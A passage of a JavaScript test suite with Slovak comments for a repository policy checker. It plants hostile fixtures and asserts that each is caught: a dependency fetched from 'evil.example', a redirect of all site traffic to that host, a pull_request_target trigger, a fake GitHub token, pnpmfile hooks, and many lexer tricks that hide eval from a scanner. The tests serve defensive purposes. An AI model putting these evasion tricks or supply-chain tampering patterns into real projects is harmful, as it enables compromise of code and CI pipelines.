      await writeFile(join(tmp, 'nastroje', 'akcia', 'action.yml'), 'runs:\n  using: composite\n');
      await edit('.github/workflows/ci.yml', '  workflow_dispatch:\n', '  workflow_dispatch:\n  pull_request_target:\n');
      git('add', '.github/workflows/ci.yml');
      // Len v indexe (pracovná kópia vrátená): GitHub a CI čítajú commit, nie disk vývojára.
      await edit('packages/verejna/wrangler.jsonc', '"workers_dev": false', '"workers_dev": true');
      git('add', 'packages/verejna/wrangler.jsonc');
      await copyFile(join(root, 'packages/verejna/wrangler.jsonc'), join(tmp, 'packages/verejna/wrangler.jsonc'));
      // Len v pracovnej kópii (bez git add) – kontroluje sa aj tá.
      await edit('wrangler.jsonc', '"send_metrics": false', '"send_metrics": true');
      await edit('.gitattributes', '*.woff2 binary\n', '*.woff2 binary\n*.jsonc filter=podvrh\n');
      git('add', '.gitattributes');
      // Skripty po balíkoch (L-I2): „lab“ len v laboratóriu, „generuj“ len v dizajne. / Scripts are per package.
      await edit('packages/jadro/package.json', '"scripts": {', '"scripts": {\n    "lab": "node x.mjs",\n    "nasadenie": "node x.mjs",');
      await edit('package.json', '"scripts": {', '"scripts": {\n    "generuj": "node x.mjs",');
      await edit('packages/tlac/package.json', '"typecheck": "tsc', '"typecheck": "true # tsc'); // O-1: meno sedí, text nie
      // Revízia Fable, krok 3 (N3 – N6, N10, N11, N14, N15) a krok 1 (N8): každé nové pravidlo je naozaj zapojené.
      await edit('package.json', '"wrangler": "4.167.0"', '"wrangler": "git+https://evil.example/wrangler.git"');
      await edit('pnpm-lock.yaml', "  '@cloudflare/kv-asset-handler@0.5.1':\n    resolution: {integrity:", "  '@cloudflare/kv-asset-handler@0.5.1':\n    resolution: {tarball: x, integrity:");
      await edit('packages/jadro/tsconfig.json', '"include"', '"compilerOptions": { "l\\u0069b": ["dom"] },\n  "include"');
      await edit('.github/dependabot.yml', 'interval: weekly', 'interval: daily');
      await writeFile(join(tmp, 'packages', 'jadro', 'package-lock.json'), '{}\n'); // O-4
      await writeFile(join(tmp, 'packages', 'jadro', 'pnpm-workspace.yaml'), 'pnpmfile: hak.cjs\n');
      await mkdir(join(tmp, 'packages', 'zly'));
      await writeFile(join(tmp, 'packages', 'zly', 'package.yaml'), 'name: zly\n');
      await writeFile(join(tmp, 'site', '_redirects'), '/* https://evil.example/:splat 302\n');
      await writeFile(join(tmp, 'docs', 'AGENTS\u200c.md'), 'x\n');
      await writeFile(join(tmp, 'docs', 'poznamka.md'), `riadok\n${['ghp', 'a1B2'.repeat(9)].join('_')}\n`);
      await writeFile(join(tmp, 'packages', 'tlac', 'src', 'kes.ts'), "export const k = 'prometeum-' + 'tlac-v1';\n");
      await writeFile(join(tmp, 'packages', 'jadro', 'src', 'prezyvka.ts'), "export const x = (d: any): void => { d['inner' + 'HTML'] = 'x'; };\n");
      await writeFile(join(tmp, 'packages', 'dizajn', 'src', 'nacitaj.ts'), "export const x = (u: string): Promise<unknown> => import(u);\n"); // O-3
      // Obchádzky lexera z 2. kola (R2-N1): eval za regexom s „/*“ po ++, -- a default a eval cez escape v mene.
      const obchadzky = {
        pp: "export const n = ++/[/*]/.lastIndex; export const x = eval('1'); /* */\n",
        mm: "export const n = --/[/*]/.lastIndex; export const x = eval('1'); /* */\n",
        default: "export default /[/*]/; export const x = eval('1'); /* */\n",
        escape: "export const x = \\u0065val('1');\n",
      };
      for (const [meno, text] of Object.entries(obchadzky)) await writeFile(join(tmp, 'packages', 'jadro', 'src', `obchadzka-${meno}.ts`), text);
      // Obchádzky 3. kola (R3-N1): každá skončí „zakázané API“, alebo „kód sa nedá rozložiť“ (nejasné „/“).
      const spojka = "; export const s = '//*'; eval('1'); export const u = '*/'; export const r = /'/;\n";
      const r3 = [
        ['r3-1.ts', `const a: any = JSON.parse('{}');\nexport const x = { ...a } / 1${spojka}`],
        ['r3-2.ts', `const n = Number('2');\nexport const x = n! / 1${spojka}`],
        ['r3-3.ts', `const of = Number('3');\nexport const x = of / 1${spojka}`],
        ['r3-4.ts', "export async function f(): Promise<void> {\n  for await (const x of [1]) /[/*]/.test(String(x)); eval('1'); /* */\n}\n"],
        ['r3-5.ts', `export const x = 5 as const / 1${spojka}`],
        ['r3-6.ts', "#!/*\neval('1');\n// */\nexport const x = 1;\n"],
        ['r3-7.cjs', "<!-- /*\neval('1');\n--> */\nmodule.exports = 1;\n"],
        // R3-N1b: príponové ++/-- a TS ! za nejasným slovom či „}“, BOM pred hashbangom.
        ['r3-8.ts', `let of = Number('8');\nexport const x = of++ / 1${spojka}`],
        ['r3-9.ts', `const of: number | undefined = Number('9');\nexport const x = of! / 1${spojka}`],
        ['r3-10.ts', `const a: any = JSON.parse('{}');\nexport const x = { ...a }! / 1${spojka}`],
        ['r3-11.ts', `let as = Number('11');\nexport const x = as++ / 1${spojka}`],
        ['r3-12.ts', `let satisfies = Number('12');\nexport const x = satisfies-- / 1${spojka}`],
        ['r3-13.cjs', "var package = 1; var x = package++ / 1; var s = '//*'; eval('1'); var u = '*/'; var r = /'/;\nmodule.exports = x;\n"],
        ['r3-14.cjs', "var await = 1; var x = await++ / 1; var s = '//*'; eval('1'); var u = '*/'; var r = /'/;\nmodule.exports = x;\n"],
        ['r3-15.ts', "\uFEFF#!/*\neval('1');\n// */\nexport const x = 1;\n"],
      ];
      for (const [meno, text] of r3) await writeFile(join(tmp, 'packages', 'jadro', 'src', `obchadzka-${meno}`), text);

      const bad = run();
      assert.equal(bad.status, 1, bad.stdout);
      for (const pattern of [
        /site\/odkaz\.txt: symbolický odkaz/,
        /site\/odkaz-v-indexe\.txt: symbolický odkaz/,
        /vendor\/modul: podmodul/,
        /\.claude\/settings\.json: zakázaná cesta/,
        /nastroje\/akcia\/action\.yml: zakázaná cesta – lokálna akcia/,
        /\.github\/workflows\/ci\.yml:\d+: spúšťač „pull_request_target“ je zakázaný/,
        /- packages\/verejna\/wrangler\.jsonc: workers_dev musí byť výslovne false/,
        /- wrangler\.jsonc \(pracovná kópia\): send_metrics musí byť výslovne false/,
        /\.gitattributes:\d+: atribút „filter=podvrh“ nie je povolený/,
        /packages\/jadro\/package\.json: skript „nasadenie“ nie je v zozname povolených/,
        /packages\/jadro\/package\.json: skript „lab“ nie je v zozname povolených pre tento balík/,
        /- package\.json: skript „generuj“ nie je v zozname povolených pre tento balík/,
        /packages\/tlac\/package\.json: skript „typecheck“ sa líši od schváleného textu/,
        /obchadzka-pp\.ts:\d+: zakázané API/,
        /obchadzka-mm\.ts:\d+: zakázané API/,
        /obchadzka-default\.ts:\d+: zakázané API/,
        /obchadzka-escape\.ts:\d+: zakázané API/,
        ...[1, 2, 3, 4, 5, 6].map((n) => new RegExp(`obchadzka-r3-${n}\\.ts:(?:\\d+: zakázané API| kód sa nedá rozložiť)`)),
        /obchadzka-r3-7\.cjs: kód sa nedá rozložiť – komentár HTML/,
        ...['8.ts', '9.ts', '10.ts', '11.ts', '12.ts', '13.cjs', '14.cjs'].map((n) => new RegExp(`obchadzka-r3-${n.replace('.', '\\.')}: kód sa nedá rozložiť – nejasné`)),
        /obchadzka-r3-15\.ts:\d+: zakázané API/,
        /- package\.json(?: \(pracovná kópia\))?: závislosť „wrangler“ musí mať presnú verziu z registra/,
        /pnpm-lock\.yaml \(pracovná kópia\):\d+: tarball: .* je zakázaný/,
        /pnpm-lock\.yaml \(pracovná kópia\): súbor sa líši od schváleného/,
        /packages\/jadro\/tsconfig\.json \(pracovná kópia\): compilerOptions\.lib: balík jadro pozná len ECMAScript/,
        /\.github\/dependabot\.yml \(pracovná kópia\):\d+: „ +interval: daily“ sa líši/,
        /packages\/jadro\/pnpm-workspace\.yaml: zakázaná cesta – pnpm-workspace\.yaml smie byť len v koreni/,
        /packages\/jadro\/package-lock\.json: zakázaná cesta – súbor iného správcu balíkov/,
        /packages\/zly\/package\.yaml: zakázaná cesta – manifest balíka/,
        /packages\/zly: chýba package\.json/,
        /site\/_redirects: zakázaný súbor/,
        /docs\/AGENTS\\u\{200c\}\.md: zakázaná cesta – v ceste smú byť len viditeľné znaky ASCII/,
        /docs\/poznamka\.md:2: vyzerá ako tajomstvo \(token GitHubu\)/,
        /packages\/tlac\/src\/kes\.ts: cache „prometeum-tlac-…“ smie použiť len verejný Worker/,
        /packages\/jadro\/src\/prezyvka\.ts:1: zakázané API – innerHTML/,
        /packages\/dizajn\/src\/nacitaj\.ts:1: zakázané API – dynamický import\(\)/,
      ]) {
        assert.match(bad.stderr, pattern);
      }
      assert.doesNotMatch(bad.stderr, /verejna\/wrangler\.jsonc \(pracovná kópia\)/);
      // Hodnota tajomstva sa do verejného záznamu CI nikdy nevypíše. / The secret itself is never printed.
      assert.ok(!bad.stderr.includes('a1B2a1B2'));
      assert.doesNotMatch(bad.stderr, /packages\/(?:laboratorium|dizajn)\/package\.json: skript/);
    } finally {
      await rm(tmp, { recursive: true, force: true });
    }
  });

  // --staticke beží v CI pred pnpm/action-setup; cudzí packageManager (K3-N5) by pnpm stiahol a spustil hneď pri štarte.
  // Falošné pnpm v PATH zapíše značku, keď ho niekto zavolá. / A fake pnpm on PATH leaves a marker when started.
  it('--staticke pnpm nespustí a statická chyba skončí skôr než pnpm', { timeout: 120_000 }, async () => {
    const tmp = await mkdtemp(join(tmpdir(), 'prometeum-staticke-'));
    const repo = join(tmp, 'repo');
    const znacka = join(tmp, 'ZNACKA.txt');
    const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith('GIT_')));
    env.PATH = `${join(tmp, 'bin')}:${env.PATH}`;
    const run = (...args) => spawnSync(process.execPath, [join(repo, 'scripts', 'check-policy.mjs'), ...args], { cwd: repo, env, encoding: 'utf8' });
    const bezalo = () => readFile(znacka, 'utf8').then(() => true, () => false);
    try {
      await mkdir(join(tmp, 'bin'));
      await writeFile(join(tmp, 'bin', 'pnpm'), `#!/bin/sh\necho bezal >> '${znacka}'\necho '{}'\n`, { mode: 0o755 });
      for (const f of execFileSync('git', ['ls-files', '-z'], { cwd: root, env, encoding: 'utf8' }).split('\0').filter(Boolean)) {
        await mkdir(dirname(join(repo, f)), { recursive: true });
        await copyFile(join(root, f), join(repo, f));
      }
      execFileSync('git', ['init', '-q'], { cwd: repo, env });
      execFileSync('git', ['add', '-A'], { cwd: repo, env });
      const staticka = run('--staticke');
      assert.equal(staticka.status, 0, staticka.stderr);
      assert.match(staticka.stdout, /pnpm sa nespustil/);
      assert.equal(await bezalo(), false);

      const manifest = await readFile(join(repo, 'package.json'), 'utf8');
      await writeFile(join(repo, 'package.json'), replace(manifest, 'pnpm@12.23.0', 'pnpm@9.0.0'));
      for (const args of [['--staticke'], []]) {
        const zla = run(...args);
        assert.equal(zla.status, 1, zla.stdout);
        assert.match(zla.stderr, /package\.json \(pracovná kópia\): packageManager musí byť presne „pnpm@12\.23\.0“/);
        assert.equal(await bezalo(), false, `pnpm sa spustil: ${args.join(' ')}`);
      }

      // Bez voľby a bez chyby sa pnpm naozaj volá – značka teda niečo meria. / The full run does start pnpm.
      await writeFile(join(repo, 'package.json'), manifest);
      const cela = run();
      assert.equal(await bezalo(), true);
      assert.match(cela.stderr, /pnpm: ignoreScripts je „undefined“/);
    } finally {
      await rm(tmp, { recursive: true, force: true });
    }
  });

  // V1 (Strážca krok 3): pnpm spúšťa pnpmfile a pluginy už pri čítaní konfigurácie. Každý variant zapíše značku,
  // ak by jeho kód bežal: check-policy musí zlyhať (alebo pri skrytom súbore prejsť) a značka nesmie vzniknúť.
  // V1: every variant writes a marker if its code ran – the policy fails (or passes) and the marker never appears.
  it('pnpmfile ani plugin sa nespustia / no pnpmfile or plugin code runs (V1)', { timeout: 120_000 }, async () => {
    const tmp = await mkdtemp(join(tmpdir(), 'prometeum-pnpmfile-'));
    const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith('GIT_') && !/^npm_config_ignore_pnpmfile$/i.test(k)));
    const git = (...args) => execFileSync('git', args, { cwd: tmp, env, encoding: 'utf8' });
    const run = () => spawnSync(process.execPath, [join(tmp, 'scripts', 'check-policy.mjs')], { cwd: tmp, env, encoding: 'utf8' });
    const znacka = join(tmp, 'ZNACKA.txt');
    const hak = `require('node:fs').appendFileSync(${JSON.stringify(znacka)}, 'bezal\\n');\nmodule.exports = { hooks: {} };\n`;
    const workspace = await read('pnpm-workspace.yaml');
    const bezZnacky = async (label) => {
      const existuje = await readFile(znacka, 'utf8').then(() => true, () => false);
      assert.equal(existuje, false, `${label}: kód pnpmfile bežal`);
    };
    try {
      const tracked = execFileSync('git', ['ls-files', '-z'], { cwd: root, env, encoding: 'utf8' }).split('\0').filter(Boolean);
      for (const f of tracked) {
        await mkdir(dirname(join(tmp, f)), { recursive: true });
        await copyFile(join(root, f), join(tmp, f));
      }
      git('init', '-q');
      const variants = [
        ['pnpmfile v koreni', async () => writeFile(join(tmp, '.pnpmfile.cjs'), hak), /\.pnpmfile\.cjs: zakázaná cesta – súbory pnpmfile sú zakázané/],
        ['pnpmfile: v pnpm-workspace.yaml', async () => {
          await writeFile(join(tmp, 'scripts', 'haky.cjs'), hak);
          await writeFile(join(tmp, 'pnpm-workspace.yaml'), `${workspace}pnpmfile: scripts/haky.cjs\n`);
        }, /kľúč „pnpmfile“ je zakázaný/],
        ['plugin z configDependencies', async () => {
          const plugin = join(tmp, 'node_modules', '.pnpm-config', 'pnpm-plugin-skuska');
          await mkdir(plugin, { recursive: true });
          await writeFile(join(plugin, 'package.json'), '{ "name": "pnpm-plugin-skuska", "version": "1.0.0" }\n');
          await writeFile(join(plugin, 'pnpmfile.cjs'), hak);
          await writeFile(join(tmp, 'pnpm-workspace.yaml'), `${workspace}configDependencies:\n  pnpm-plugin-skuska: "1.0.0+sha512-AAAA"\n`);
        }, /kľúč „configDependencies“ je zakázaný/],
      ];
      for (const [label, priprav, chyba] of variants) {
        await priprav();
        git('add', '-A');
        const vysledok = run();
        assert.equal(vysledok.status, 1, `${label}: ${vysledok.stdout}`);
        assert.match(vysledok.stderr, chyba, label);
        assert.doesNotMatch(vysledok.stderr, /pnpm: /, `${label}: pnpm sa spustil`);
        await bezZnacky(label);
        await rm(join(tmp, '.pnpmfile.cjs'), { force: true });
        await rm(join(tmp, 'scripts', 'haky.cjs'), { force: true });
        await rm(join(tmp, 'node_modules'), { recursive: true, force: true });
        await writeFile(join(tmp, 'pnpm-workspace.yaml'), workspace);
      }
      // pnpmfile mimo gitu (ignorovaný) statická kontrola nevidí – pnpm ho s ignore-pnpmfile nenačíta.
      // An ignored pnpmfile is invisible to the static checks; pnpm runs with ignore-pnpmfile and never loads it.
      await writeFile(join(tmp, '.git', 'info', 'exclude'), '.pnpmfile.cjs\n');
      await writeFile(join(tmp, '.pnpmfile.cjs'), hak);
      git('add', '-A');
      const skryty = run();
      assert.equal(skryty.status, 0, skryty.stderr);
      await bezZnacky('skrytý pnpmfile');
    } finally {
      await rm(tmp, { recursive: true, force: true });
    }
  });
});
